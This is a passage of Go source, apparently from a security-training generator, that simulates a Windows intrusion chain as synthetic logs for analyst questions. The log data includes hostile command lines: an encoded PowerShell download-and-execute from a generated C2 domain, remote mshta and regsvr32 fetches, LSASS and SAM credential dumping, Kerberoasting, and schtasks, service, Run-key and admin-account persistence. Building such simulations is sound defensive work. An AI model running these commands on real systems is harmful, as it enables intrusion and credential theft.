// Copyright 2026 The Signalith authors
// SPDX-License-Identifier: Apache-2.0

package learnfinal

import (
	"encoding/base64"
	"fmt"
	"strings"
	"time"
	"unicode/utf16"
)

// The intrusion: the one story that is the real attack. It always runs the
// whole chain, and each stage has variants, so the shape differs from
// scenario to scenario:
//
//	entry     how they got in (5 templates: a macro document, a disk image
//	          with a shortcut, a downloaded installer, a password spray
//	          against the remote desktop server, a web shell on the
//	          internet-facing web server)
//	exec      what ran the first command (5)
//	cred      how they took credentials (4)
//	lateral   how they moved with them (4), to 1 to 3 servers
//	persist   how they kept access (4), on the first host or the first
//	          server they moved to
//	exfil     what they did at the end (5): upload to a storage site, over
//	          the C2 channel, over FTP, ransomware, DNS tunnelling
//
// Each variant names its ATT&CK technique. The stage times follow one
// another with random gaps; the whole chain fits in the six hours.

type variant struct {
	id, technique, desc string
}

var (
	entryVariants = []variant{
		{"macro", "T1566.001", "A macro in an Office document attached to an e-mail"},
		{"iso", "T1566.001", "A shortcut inside a disk image attached to an e-mail"},
		{"link", "T1566.002", "A program downloaded from a link in an e-mail"},
		{"rdpspray", "T1110.003", "A password spray against the internet-facing remote desktop server"},
		{"webshell", "T1190", "A web shell uploaded through the internet-facing web application"},
	}
	execVariants = []variant{
		{"powershell", "T1059.001", "PowerShell"},
		{"mshta", "T1218.005", "Mshta"},
		{"rundll32", "T1218.011", "Rundll32"},
		{"regsvr32", "T1218.010", "Regsvr32"},
		{"wscript", "T1059.007", "JavaScript"},
	}
	credVariants = []variant{
		{"comsvcs", "T1003.001", "LSASS memory with comsvcs.dll"},
		{"procdump", "T1003.001", "LSASS memory with ProcDump"},
		{"sam", "T1003.002", "Security Account Manager"},
		{"kerberoast", "T1558.003", "Kerberoasting"},
	}
	lateralVariants = []variant{
		{"psexec", "T1021.002", "SMB/Windows Admin Shares"},
		{"rdp", "T1021.001", "Remote Desktop Protocol"},
		{"winrm", "T1021.006", "Windows Remote Management"},
		{"wmi", "T1047", "Windows Management Instrumentation"},
	}
	persistVariants = []variant{
		{"task", "T1053.005", "Scheduled Task"},
		{"service", "T1543.003", "Windows Service"},
		{"runkey", "T1547.001", "Registry Run Keys"},
		{"account", "T1136.001", "Local Account"},
	}
	exfilVariants = []variant{
		{"cloud", "T1567.002", "Exfiltration to Cloud Storage"},
		{"c2", "T1041", "Exfiltration Over C2 Channel"},
		{"ftp", "T1048.003", "Exfiltration Over Unencrypted Non-C2 Protocol"},
		{"ransom", "T1486", "Data Encrypted for Impact"},
		{"dns", "T1048.003", "Exfiltration over DNS"},
	}
)

// intrusion is what the intrusion did: the variants it took and the
// entities and times the questions ask about.
type intrusion struct {
	entry, exec, cred, lateral, persist, exfil variant
	persistOnTarget                            bool

	p0     *host   // the first host compromised
	victim *person // whose account was taken first (nil for the web shell)
	atkIP  string  // the outside address of the entry (spray, web shell), else ""
	spray  int     // accounts the spray tried

	stageDomain string // where the first stage came from (link entry), else ""
	c2Domain    string
	c2IP        string
	implant     string // the implant's full path on p0
	implantHash string // its SHA-256, lower case
	parent      string // the program that started the first command
	firstCmd    time.Time
	firstConn   time.Time // the first connection to the C2 address

	stolen      string  // the account used to move
	stolenAdmin *person // when the stolen account is an admin's
	targets     []*host // hosts signed in to with it, in order
	lmFirst     time.Time
	roasted     int // services asked for RC4 tickets (kerberoast)

	c2conns   int       // conn records from p0 to the C2 address
	lastMove  time.Time // the last move's time
	lastShell proc      // the shell of the last move

	persistHost *host
	persistName string // task, service or Run value name
	persistTime time.Time
	newAccount  string // the account created (account persistence)

	exfilHost   *host
	exfilDomain string // where data went, when a domain says it
	exfilIP     string
	exfilTime   time.Time // the first byte out (for ransomware: the shadow copies' deletion)
	exfilTool   time.Time // when the tool that sent it started, if it was started for that
	ransomExt   string
	encrypted   int
	tunnelCount int
}

// The names the attacker's files and items take.
var (
	implantNames = []string{"synchost.exe", "wuauhelper.exe", "diagtrack64.exe", "msupdate32.exe", "credsvc.exe",
		"netcfgsvc.exe", "perfagent.exe", "shellsync.exe", "winhlp64.exe", "taskhelper.exe", "edgeupd.exe",
		"appcache.exe", "fontcachesvc.exe", "printnotify.exe"}
	implantDirs = []string{"CacheSync", "Diagnostics", "UpdateCache", "NetCfg", "SyncData", "PerfData", "AppCompat"}
	lureWords   = []string{"Invoice", "Remittance_Advice", "Purchase_Order", "Shipping_Update", "Payroll_Adjustment",
		"Statement", "Overdue_Notice", "Quote_Request", "Contract_Draft", "Bonus_Letter"}
	persistNames = []string{"OneSyncHelper", "UpdateCacheTask", "DiagCollector", "EdgeUpdateCore", "PerfHostSvc",
		"WinNetCfg", "ShellCacheSvc", "PrintNotifyHelper", "FontCacheRefresh", "TelemetryUploader", "AppCompatSync",
		"DriverStoreCheck", "TimeSyncHelper", "UserProfileSync", "SecurityHealthCore", "DeviceSetupHelper",
		"CloudConfigSvc", "SystemEventsBroker2", "MapsUpdateTask", "LicenseValidator"}
	newAccountNames = []string{"helpdesk_svc", "support01", "sysadm2", "itsupport", "bkpadmin", "sqlmaint",
		"printsvc2", "wsus_admin", "patchsvc", "localops"}
	ransomExts = []string{"lockd", "crpt", "enc1", "qwerty", "zphr", "kraken", "vault7", "rgnr", "blck", "xcrypt",
		"dcry", "locky2", "pays", "mmx", "tycoon", "nemty", "obscr", "cerb", "jaff", "hydra"}
	shareDirs = []string{"Finance", "HR", "Contracts", "Projects", "Payroll", "Sales", "Engineering", "Legal"}
	// serviceAccounts run services and so have service principal names:
	// anyone in the domain may ask a ticket for them.
	serviceAccounts = []string{"svc-sql", "svc-web", "svc-report", "svc-erp", "svc-crm", "svc-print", "svc-intranet"}
)

// utf16Base64 is a PowerShell -EncodedCommand: UTF-16LE, then base64.
func utf16Base64(s string) string {
	u := utf16.Encode([]rune(s))
	b := make([]byte, 2*len(u))
	for i, c := range u {
		b[2*i], b[2*i+1] = byte(c), byte(c>>8)
	}
	return base64.StdEncoding.EncodeToString(b)
}

// c2Conn records a connection to the C2 address and counts it.
func (w *world) c2Conn(t time.Time, h *host, out, in int, dur float64, lookup bool) {
	c2 := w.in
	if lookup {
		w.dns(t, h.IP, c2.c2Domain, "A", c2.c2IP)
		t = t.Add(w.g.dur(20*time.Millisecond, 300*time.Millisecond))
	}
	fl := w.newFlow(h.IP, c2.c2IP, 443)
	w.tls(t.Add(90*time.Millisecond), fl, c2.c2Domain)
	w.conn(t, fl, "tcp", "ssl", "SF", out, in, dur)
}

// buildIntrusion writes the intrusion.
func (w *world) buildIntrusion() {
	g := w.g
	in := &intrusion{
		entry:   pick(g, entryVariants),
		exec:    pick(g, execVariants),
		cred:    pick(g, credVariants),
		lateral: pick(g, lateralVariants),
		persist: pick(g, persistVariants),
		exfil:   pick(g, exfilVariants),
	}
	in.persistOnTarget = g.chance(0.5)
	w.in = in
	in.c2Domain = w.takeDomain()
	in.c2IP = w.takeIP()
	in.implantHash = w.g.hex(64)

	t0 := w.start.Add(g.dur(70*time.Minute, 110*time.Minute))
	user := ""
	var parent proc
	switch in.entry.id {
	case "macro", "iso", "link":
		in.victim = w.takeUser()
		in.p0 = in.victim.WS
		user = w.co.NetBIOS + `\` + in.victim.Login
		parent = w.entryMail(t0)
	case "rdpspray":
		in.p0 = w.takeHost("rds")
		in.victim = w.takeUser()
		user = w.co.NetBIOS + `\` + in.victim.Login
		parent = w.entrySpray(t0)
	case "webshell":
		in.p0 = w.takeHost("iis")
		user = `IIS APPPOOL\` + pick(g, []string{"portal", "orders", "support", "docs", "careers"})
		parent = w.entryWebshell(t0, user)
	}
	in.parent = strings.ToLower(baseName(parent.image))
	tImplant := w.execStage(t0.Add(g.dur(20*time.Second, 90*time.Second)), parent, user)
	implant := w.newProc(in.implant, `"`+in.implant+`"`, user)
	implant.hashes = "SHA256=" + strings.ToUpper(in.implantHash)
	if in.entry.id == "webshell" {
		implant.cwd = `C:\Windows\system32\inetsrv\`
	}
	w.beacons(tImplant.Add(g.dur(2*time.Second, 20*time.Second)), implant)

	// Discovery.
	tDisc := tImplant.Add(g.dur(6*time.Minute, 15*time.Minute))
	fs := w.byRole("fs")[0]
	for i, c := range shuffled(g, []string{`whoami /all`, `net group "Domain Admins" /domain`, `nltest /dclist:` + w.co.DNS,
		`net view \\` + fs.Name, `ipconfig /all`, `net localgroup administrators`})[:g.between(3, 5)] {
		cmd := w.newProc(pathCmd, `C:\Windows\system32\cmd.exe /c `+c, user)
		w.procCreate(in.p0, tDisc.Add(time.Duration(i)*g.dur(20*time.Second, 70*time.Second)), cmd, implant)
	}

	tCred := tDisc.Add(g.dur(8*time.Minute, 25*time.Minute))
	// Persistence on the first host comes before the move.
	if !in.persistOnTarget {
		w.persistStage(in.p0, tDisc.Add(g.dur(3*time.Minute, 6*time.Minute)), implant, in.implant, user)
	}
	w.credStage(tCred, implant, user)
	w.lateralStage(tCred.Add(g.dur(10*time.Minute, 30*time.Minute)), implant)
	last := in.targets[len(in.targets)-1]
	w.exfilStage(last, in.lastMove.Add(g.dur(20*time.Minute, 50*time.Minute)), implant)
}

// entryMail is the three e-mail entries; it returns the process that
// starts the first command.
func (w *world) entryMail(t0 time.Time) proc {
	g, in := w.g, w.in
	u := in.victim
	user := w.co.NetBIOS + `\` + u.Login
	ex := w.explorer(u)
	outlook := w.newProc(pathOutlook, `"`+pathOutlook+`"`, user)
	lure := fmt.Sprintf("%s_%d", pick(g, lureWords), g.between(1000, 99999))
	switch in.entry.id {
	case "macro":
		ext := pick(g, []string{".docm", ".xlsm"})
		app := pathWord
		if ext == ".xlsm" {
			app = pathExcel
		}
		path := fmt.Sprintf(`C:\Users\%s\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\%s\%s%s`, u.Login, g.upper(8), lure, ext)
		w.fileCreate(in.p0, t0.Add(-g.dur(5*time.Second, 40*time.Second)), outlook, path)
		doc := w.newProc(app, fmt.Sprintf(`"%s" /n "%s" /o ""`, app, path), user)
		doc.cwd = `C:\Users\` + u.Login + `\Documents\`
		w.procCreate(in.p0, t0, doc, outlook)
		return doc
	case "iso":
		path := fmt.Sprintf(`C:\Users\%s\Downloads\%s.iso`, u.Login, lure)
		w.fileCreate(in.p0, t0.Add(-g.dur(30*time.Second, 90*time.Second)), outlook, path)
		return ex
	default: // link
		in.stageDomain = w.takeDomain()
		ip := w.takeIP()
		zip := lure + ".zip"
		url := "https://" + in.stageDomain + "/d/" + g.alnum(10)
		w.dns(t0.Add(-70*time.Second), in.p0.IP, in.stageDomain, "A", ip)
		w.httpReq(t0.Add(-69*time.Second), in.p0.IP, ip, in.stageDomain, "GET", strings.TrimPrefix(url, "https://"+in.stageDomain)+"/"+zip,
			"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
			200, 0, g.between(300000, 2000000))
		// The link was clicked in Outlook, which opened the browser on it.
		edge := w.newProc(pathEdge, fmt.Sprintf(`"%s" --single-argument %s`, pathEdge, url), user)
		w.procCreate(in.p0, t0.Add(-75*time.Second), edge, outlook)
		w.fileCreate(in.p0, t0.Add(-60*time.Second), edge, fmt.Sprintf(`C:\Users\%s\Downloads\%s`, u.Login, zip))
		exe := w.newProc(fmt.Sprintf(`C:\Users\%s\Downloads\%s\%s.exe`, u.Login, lure, lure),
			fmt.Sprintf(`"C:\Users\%s\Downloads\%s\%s.exe"`, u.Login, lure, lure), user)
		exe.hashes = "SHA256=" + strings.ToUpper(g.hex(64))
		w.procCreate(in.p0, t0, exe, ex)
		return exe
	}
}

// entrySpray is a password spray against the remote desktop server from
// one outside address, one try per account, slowly; the victim's works.
func (w *world) entrySpray(t0 time.Time) proc {
	g, in := w.g, w.in
	in.atkIP = w.takeIP()
	rds := in.p0
	var tried []string
	k := g.between(7, 13)
	for _, p := range shuffled(g, w.people) {
		if p.Login != in.victim.Login && p.AdminLogin == "" && len(tried) < k {
			tried = append(tried, p.Login)
		}
	}
	for _, bogus := range shuffled(g, []string{"admin", "test", "user", "scan", "temp", "reception"})[:g.between(0, 3)] {
		tried = append(tried, bogus)
	}
	tried = shuffled(g, tried)
	in.spray = len(tried) + 1
	src := "DESKTOP-" + g.upper(7)
	gap := g.dur(70*time.Second, 200*time.Second)
	t := t0.Add(-time.Duration(len(tried)) * gap).Add(-gap / 2)
	for i, a := range tried {
		ti := t.Add(time.Duration(i) * gap).Add(g.dur(0, 20*time.Second))
		sub := "0xc000006a"
		if w.byLogin[a] == nil {
			sub = "0xc0000064"
		}
		w.logonFail(rds, ti, a, w.co.NetBIOS, 3, in.atkIP, src, sub)
		fl := w.newFlow(in.atkIP, rds.IP, 3389)
		w.conn(ti.Add(-time.Second), fl, "tcp", "ssl", "RSTO", g.between(1500, 3000), g.between(2000, 5000), 1.2)
	}
	w.logon(rds, t0, in.victim.Login, w.co.NetBIOS, 10, in.atkIP, src, "Negotiate")
	fl := w.newFlow(in.atkIP, rds.IP, 3389)
	w.conn(t0.Add(-2*time.Second), fl, "tcp", "ssl,rdp", "SF", g.between(500000, 3000000), g.between(5000000, 30000000), float64(g.between(1800, 3600)))
	ex := w.explorer(in.victim)
	w.procCreate(rds, t0.Add(g.dur(5*time.Second, 15*time.Second)), ex, w.newProc(`C:\Windows\System32\userinit.exe`, `C:\Windows\system32\userinit.exe`, w.co.NetBIOS+`\`+in.victim.Login))
	return ex
}

// entryWebshell is an upload through the web application's form, then
// commands through the uploaded page.
func (w *world) entryWebshell(t0 time.Time, user string) proc {
	g, in := w.g, w.in
	in.atkIP = w.takeIP()
	iis := in.p0
	app := strings.TrimPrefix(user, `IIS APPPOOL\`)
	shell := pick(g, []string{"help", "status", "img", "cache", "thumb", "upload2"}) + g.hex(4) + ".aspx"
	ua := "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
	tu := t0.Add(-g.dur(4*time.Minute, 10*time.Minute))
	for i, u := range []string{"/" + app + "/", "/" + app + "/login.aspx", "/" + app + "/upload.aspx"} {
		w.httpReq(tu.Add(-time.Duration(3-i)*g.dur(10*time.Second, 50*time.Second)), in.atkIP, iis.IP, iis.Name+"."+w.co.DNS, "GET", u, ua, 200, 0, g.between(2000, 30000))
	}
	w.httpReq(tu, in.atkIP, iis.IP, iis.Name+"."+w.co.DNS, "POST", "/"+app+"/upload.aspx", ua, 200, g.between(2000, 9000), g.between(300, 2000))
	w3 := w.newProc(pathW3wp, fmt.Sprintf(`c:\windows\system32\inetsrv\w3wp.exe -ap "%s" -v "v4.0" -l "webengine4.dll"`, app), user)
	w.fileCreate(iis, tu.Add(400*time.Millisecond), w3, fmt.Sprintf(`C:\inetpub\wwwroot\%s\uploads\%s`, app, shell))
	for i := range g.between(2, 4) {
		ti := tu.Add(g.dur(40*time.Second, 90*time.Second)).Add(time.Duration(i) * g.dur(20*time.Second, 60*time.Second))
		if ti.After(t0.Add(-5 * time.Second)) {
			break
		}
		w.httpReq(ti, in.atkIP, iis.IP, iis.Name+"."+w.co.DNS, "POST", "/"+app+"/uploads/"+shell, ua, 200, g.between(60, 400), g.between(100, 3000))
	}
	w.httpReq(t0.Add(-time.Second), in.atkIP, iis.IP, iis.Name+"."+w.co.DNS, "POST", "/"+app+"/uploads/"+shell, ua, 200, g.between(200, 900), g.between(50, 300))
	return w3
}

// execStage runs the first command, which fetches and starts the
// implant; it returns when the implant started.
func (w *world) execStage(t time.Time, parent proc, user string) time.Time {
	g, in := w.g, w.in
	h := in.p0
	in.firstCmd = t
	dir := `C:\ProgramData\` + pick(g, implantDirs)
	if in.entry.id != "webshell" && in.victim != nil && in.entry.id != "rdpspray" && g.chance(0.5) {
		dir = fmt.Sprintf(`C:\Users\%s\AppData\Local\%s`, in.victim.Login, pick(g, implantDirs))
	}
	in.implant = dir + `\` + pick(g, implantNames)
	local := fmt.Sprintf(`C:\Users\Public\%s`, g.alnum(6))
	if in.entry.id == "iso" {
		local = `E:\` + pick(g, []string{"data", "files", "docs"})
	} else if in.entry.id == "webshell" {
		local = `C:\Windows\Temp\` + g.alnum(6)
	}
	path := "/" + pick(g, []string{"cdn", "static", "assets", "api/v2", "lib"}) + "/" + g.alnum(8)
	var p proc
	switch in.exec.id {
	case "powershell":
		script := fmt.Sprintf(`IEX (New-Object Net.WebClient).DownloadString('https://%s%s')`, in.c2Domain, path)
		p = w.newProc(pathPS, "powershell.exe -nop -w hidden -enc "+utf16Base64(script), user)
	case "mshta":
		p = w.newProc(`C:\Windows\System32\mshta.exe`, fmt.Sprintf(`"C:\Windows\System32\mshta.exe" https://%s%s.hta`, in.c2Domain, path), user)
	case "rundll32":
		dll := local + `\` + g.alnum(5) + ".dll"
		if in.entry.id != "iso" {
			w.fileCreate(h, t.Add(-2*time.Second), parent, dll)
		}
		p = w.newProc(pathRundll, fmt.Sprintf(`"C:\Windows\System32\rundll32.exe" %s,%s`, dll, pick(g, []string{"DllRegisterServer", "Start", "RunW", "Init"})), user)
	case "regsvr32":
		p = w.newProc(`C:\Windows\System32\regsvr32.exe`, fmt.Sprintf(`regsvr32.exe /s /n /u /i:https://%s%s.sct scrobj.dll`, in.c2Domain, path), user)
	case "wscript":
		js := local + `\` + g.alnum(5) + ".js"
		if in.entry.id != "iso" {
			w.fileCreate(h, t.Add(-2*time.Second), parent, js)
		}
		p = w.newProc(`C:\Windows\System32\wscript.exe`, fmt.Sprintf(`"C:\Windows\System32\wscript.exe" "%s"`, js), user)
	}
	p.cwd = parent.cwd
	w.procCreate(h, t, p, parent)
	// The first stage fetches the implant from the C2 domain.
	tf := t.Add(g.dur(2*time.Second, 6*time.Second))
	fl := w.newFlow(h.IP, in.c2IP, 443)
	w.dns(tf, h.IP, in.c2Domain, "A", in.c2IP)
	w.netConnect(h, tf.Add(100*time.Millisecond), p, fl, in.c2Domain)
	w.tls(tf.Add(150*time.Millisecond), fl, in.c2Domain)
	in.firstConn = tf.Add(100 * time.Millisecond)
	w.conn(in.firstConn, fl, "tcp", "ssl", "SF", g.between(600, 1500), g.between(180000, 900000), round3(1+float64(g.intn(4000))/1000))
	in.c2conns++
	tw := tf.Add(g.dur(3*time.Second, 20*time.Second))
	w.fileCreate(h, tw, p, in.implant)
	ti := tw.Add(g.dur(2*time.Second, 30*time.Second))
	implant := w.newProc(in.implant, `"`+in.implant+`"`, user)
	implant.hashes = "SHA256=" + strings.ToUpper(in.implantHash)
	implant.guid, implant.pid = w.g.guid(), 1000+g.intn(30000)
	w.procCreate(h, ti, implant, p)
	return ti
}

// beacons are the implant's check-ins: one HTTPS connection to the C2
// address every few minutes, until the window ends. Its name is looked
// up again when the cached answer runs out.
func (w *world) beacons(t time.Time, implant proc) {
	g, in := w.g, w.in
	fl := w.newFlow(in.p0.IP, in.c2IP, 443)
	w.netConnect(in.p0, t, implant, fl, in.c2Domain)
	n := 0
	for ; t.Before(w.end.Add(-30 * time.Second)); t = t.Add(g.dur(4*time.Minute, 9*time.Minute)) {
		w.c2Conn(t, in.p0, g.between(300, 1200), g.between(200, 6000), round3(0.2+float64(g.intn(1800))/1000), n%5 == 0)
		in.c2conns++
		n++
	}
}

// credStage takes credentials, and decides the account used to move.
func (w *world) credStage(t time.Time, implant proc, user string) {
	g, in := w.g, w.in
	h := in.p0
	system := `NT AUTHORITY\SYSTEM`
	switch in.cred.id {
	case "comsvcs", "procdump":
		// An admin signed in to the host earlier (a help desk visit), so
		// their credentials were in LSASS's memory.
		a := w.takeAdmin()
		in.stolenAdmin = a
		in.stolen = a.AdminLogin
		w.logon(h, t.Add(-g.dur(4*time.Minute, 9*time.Minute)), a.AdminLogin, w.co.NetBIOS, 10, a.WS.IP, a.WS.Name, "Negotiate")
		lsass := w.newProc(pathLsass, `C:\Windows\system32\lsass.exe`, system)
		lsass.pid = 600 + g.intn(300)
		dump := `C:\ProgramData\` + g.alnum(6) + ".dmp"
		var p proc
		if in.cred.id == "comsvcs" {
			p = w.newProc(pathRundll, fmt.Sprintf(`"C:\Windows\System32\rundll32.exe" C:\Windows\System32\comsvcs.dll, MiniDump %d %s full`, lsass.pid, dump), system)
		} else {
			pd := `C:\ProgramData\` + g.alnum(4) + `\procdump64.exe`
			w.fileCreate(h, t.Add(-40*time.Second), implant, pd)
			p = w.newProc(pd, pd+" -accepteula -ma lsass.exe "+dump, system)
		}
		p.integrity = "System"
		w.procCreate(h, t, p, implant)
		w.procAccess(h, t.Add(300*time.Millisecond), p, lsass, "0x1fffff")
		w.fileCreate(h, t.Add(2*time.Second), p, dump)
	case "sam":
		// The local Administrator's password is the same on every
		// server: its hash moves the attacker everywhere.
		in.stolen = "Administrator"
		for i, hive := range []string{"SAM", "SYSTEM", "SECURITY"} {
			p := w.newProc(pathReg, fmt.Sprintf(`reg.exe save HKLM\%s C:\ProgramData\%s.save /y`, hive, strings.ToLower(hive[:2])+g.alnum(3)), system)
			p.integrity = "System"
			w.procCreate(h, t.Add(time.Duration(i)*g.dur(3*time.Second, 12*time.Second)), p, implant)
		}
	case "kerberoast":
		dc := w.byRole("dc")[0]
		ps := w.newProc(pathPS, `powershell.exe -nop -c "Add-Type -AssemblyName System.IdentityModel; Get-ADUser -Filter {ServicePrincipalName -like '*'} -Properties ServicePrincipalName | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.ServicePrincipalName[0] }"`, user)
		w.procCreate(h, t, ps, implant)
		k := g.between(3, 6)
		in.roasted = k
		account := strings.TrimPrefix(user, w.co.NetBIOS+`\`)
		if in.victim == nil {
			account = strings.ToUpper(h.Name) + "$"
		}
		spns := shuffled(g, serviceAccounts)[:k]
		for i, s := range spns {
			w.serviceTicket(dc, t.Add(time.Duration(i)*g.dur(200*time.Millisecond, 900*time.Millisecond)).Add(time.Second), account, s, "0x17", h.IP)
		}
		// The one cracked offline is the one they go on to use.
		in.stolen = pick(g, spns)
	}
}

// lateralStage signs in to 1 to 3 servers with the stolen account.
func (w *world) lateralStage(t time.Time, implant proc) {
	g, in := w.g, w.in
	roles := []string{"fs", "sql", "app", "dc"}
	if in.stolen == "Administrator" {
		roles = []string{"fs", "sql", "app"} // a domain controller has no local Administrator
	}
	n := g.between(1, 3)
	for i := range n {
		tgt := w.takeHost(roles...)
		in.targets = append(in.targets, tgt)
		if i == 0 {
			in.lmFirst = t
		}
		w.moveTo(tgt, t)
		in.lastMove = t
		if i == 0 && in.persistOnTarget {
			w.persistStage(tgt, t.Add(g.dur(3*time.Minute, 9*time.Minute)), proc{}, `C:\Windows\Temp\`+baseName(in.implant), "")
		}
		t = t.Add(g.dur(12*time.Minute, 25*time.Minute))
	}
}

// moveTo is one move to tgt.
func (w *world) moveTo(tgt *host, t time.Time) {
	g, in := w.g, w.in
	p0 := in.p0
	domain := w.co.NetBIOS
	if in.stolen == "Administrator" {
		domain = strings.ToUpper(tgt.Name)
	}
	acct := domain + `\` + in.stolen
	system := `NT AUTHORITY\SYSTEM`
	svc := w.newProc(pathServices, `C:\Windows\system32\services.exe`, system)
	var shell proc
	switch in.lateral.id {
	case "psexec":
		fl := w.newFlow(p0.IP, tgt.IP, 445)
		w.conn(t.Add(-time.Second), fl, "tcp", "smb", "SF", g.between(400000, 900000), g.between(20000, 90000), float64(g.between(60, 900)))
		w.logon(tgt, t, in.stolen, domain, 3, p0.IP, p0.Name, "NTLM")
		w.serviceInstalled(tgt, t.Add(2*time.Second), in.stolen, domain, "PSEXESVC", `%SystemRoot%\PSEXESVC.exe`, "LocalSystem")
		ps := w.newProc(`C:\Windows\PSEXESVC.exe`, `C:\Windows\PSEXESVC.exe`, system)
		w.procCreate(tgt, t.Add(3*time.Second), ps, svc)
		shell = w.newProc(pathCmd, `"cmd.exe"`, acct)
		w.procCreate(tgt, t.Add(5*time.Second), shell, ps)
	case "rdp":
		fl := w.newFlow(p0.IP, tgt.IP, 3389)
		w.conn(t.Add(-2*time.Second), fl, "tcp", "ssl,rdp", "SF", g.between(300000, 2000000), g.between(3000000, 20000000), float64(g.between(600, 2400)))
		w.logon(tgt, t, in.stolen, domain, 10, p0.IP, p0.Name, "Negotiate")
		ex := w.newProc(pathExplorer, pathExplorer, acct)
		w.procCreate(tgt, t.Add(g.dur(5*time.Second, 12*time.Second)), ex, w.newProc(`C:\Windows\System32\userinit.exe`, `C:\Windows\system32\userinit.exe`, acct))
		shell = w.newProc(pathCmd, `"C:\Windows\system32\cmd.exe"`, acct)
		w.procCreate(tgt, t.Add(g.dur(20*time.Second, 60*time.Second)), shell, ex)
	case "winrm":
		fl := w.newFlow(p0.IP, tgt.IP, 5985)
		w.conn(t.Add(-time.Second), fl, "tcp", "http", "SF", g.between(20000, 90000), g.between(20000, 300000), float64(g.between(60, 900)))
		w.logon(tgt, t, in.stolen, domain, 3, p0.IP, p0.Name, "Kerberos")
		host := w.newProc(`C:\Windows\System32\wsmprovhost.exe`, `C:\Windows\system32\wsmprovhost.exe -Embedding`, acct)
		w.procCreate(tgt, t.Add(time.Second), host, w.newProc(pathSvchost, `C:\Windows\system32\svchost.exe -k DcomLaunch -p`, system))
		shell = w.newProc(pathPS, `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoLogo -NonInteractive`, acct)
		w.procCreate(tgt, t.Add(3*time.Second), shell, host)
	case "wmi":
		fl := w.newFlow(p0.IP, tgt.IP, 135)
		w.conn(t.Add(-2*time.Second), fl, "tcp", "dce_rpc", "SF", g.between(1000, 4000), g.between(1000, 4000), 0.3)
		fl2 := w.newFlow(p0.IP, tgt.IP, 49152+g.intn(16000))
		w.conn(t.Add(-time.Second), fl2, "tcp", "dce_rpc", "SF", g.between(5000, 40000), g.between(2000, 20000), float64(g.between(30, 600)))
		w.logon(tgt, t, in.stolen, domain, 3, p0.IP, p0.Name, "NTLM")
		wmi := w.newProc(`C:\Windows\System32\wbem\WmiPrvSE.exe`, `C:\Windows\system32\wbem\wmiprvse.exe -secured -Embedding`, `NT AUTHORITY\NETWORK SERVICE`)
		shell = w.newProc(pathCmd, fmt.Sprintf(`cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__%d.%d 2>&1`, t.Unix(), g.between(1000000, 9999999)), acct)
		w.procCreate(tgt, t.Add(time.Second), shell, wmi)
	}
	// A look around once in.
	for i, c := range []string{"hostname", `dir D:\Shares`, "quser"}[:g.between(1, 3)] {
		p := w.newProc(pathCmd, `C:\Windows\system32\cmd.exe /c `+c, acct)
		w.procCreate(tgt, t.Add(time.Duration(i+1)*g.dur(30*time.Second, 90*time.Second)), p, shell)
	}
	in.lastShell = shell
}

// persistStage creates the item that keeps the attacker's access on h,
// pointing at path. parent is the process that does it (the implant on
// the first host; a shell on a server).
func (w *world) persistStage(h *host, t time.Time, parent proc, path, user string) {
	g, in := w.g, w.in
	in.persistHost = h
	in.persistTime = t
	acctName, domain := in.stolen, w.co.NetBIOS
	if user == "" {
		if in.stolen == "Administrator" {
			domain = strings.ToUpper(h.Name)
		}
		user = domain + `\` + acctName
		parent = in.lastShell
		// The implant is copied over first.
		w.fileCreate(h, t.Add(-g.dur(20*time.Second, 60*time.Second)), w.newProc("System", "System", `NT AUTHORITY\SYSTEM`), path)
	} else {
		acctName = strings.TrimPrefix(strings.TrimPrefix(user, w.co.NetBIOS+`\`), `IIS APPPOOL\`)
		if strings.HasPrefix(user, `IIS APPPOOL\`) {
			acctName, domain = strings.ToUpper(h.Name)+"$", w.co.NetBIOS
		}
	}
	name := pick(g, persistNames)
	switch in.persist.id {
	case "task":
		in.persistName = name
		p := w.newProc(pathSchtasks, fmt.Sprintf(`schtasks.exe /create /tn "%s" /tr "%s" /sc onlogon /ru SYSTEM /rl HIGHEST /f`, name, path), user)
		w.procCreate(h, t, p, parent)
		w.taskCreated(h, t.Add(400*time.Millisecond), acctName, domain, `\`+name, path, "", "S-1-5-18")
	case "service":
		in.persistName = name
		p := w.newProc(pathSc, fmt.Sprintf(`sc.exe create %s binPath= "%s" start= auto DisplayName= "%s"`, name, path, name), user)
		w.procCreate(h, t, p, parent)
		w.serviceInstalled(h, t.Add(300*time.Millisecond), acctName, domain, name, path, "LocalSystem")
	case "runkey":
		in.persistName = name
		key := `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
		target := `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\` + name
		if in.victim != nil && h == in.p0 && in.entry.id != "rdpspray" {
			key = `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
			target = `HKU\` + in.victim.SID + `\Software\Microsoft\Windows\CurrentVersion\Run\` + name
		}
		p := w.newProc(pathReg, fmt.Sprintf(`reg.exe add %s /v %s /t REG_SZ /d "%s" /f`, key, name, path), user)
		w.procCreate(h, t, p, parent)
		w.regSet(h, t.Add(200*time.Millisecond), p, target, path)
	case "account":
		acc := pick(g, newAccountNames)
		in.newAccount = acc
		in.persistName = acc
		pw := g.alnum(12) + "!"
		p := w.newProc(pathNet, fmt.Sprintf(`net user %s %s /add`, acc, pw), user)
		w.procCreate(h, t, p, parent)
		w.accountCreated(h, t.Add(300*time.Millisecond), acc, strings.ToUpper(h.Name), acctName, domain)
		p2 := w.newProc(pathNet, fmt.Sprintf(`net localgroup administrators %s /add`, acc), user)
		w.procCreate(h, t.Add(g.dur(5*time.Second, 20*time.Second)), p2, parent)
		w.groupAdded(h, t.Add(g.dur(21*time.Second, 25*time.Second)), 4732, acc, "Administrators", "Builtin", acctName, domain)
	}
}

// exfilStage is the end of the chain, on host last (the last server
// reached).
func (w *world) exfilStage(last *host, t time.Time, implant proc) {
	g, in := w.g, w.in
	acctDomain := w.co.NetBIOS
	if in.stolen == "Administrator" {
		acctDomain = strings.ToUpper(last.Name)
	}
	acct := acctDomain + `\` + in.stolen
	shell := in.lastShell
	dept := pick(g, shareDirs)
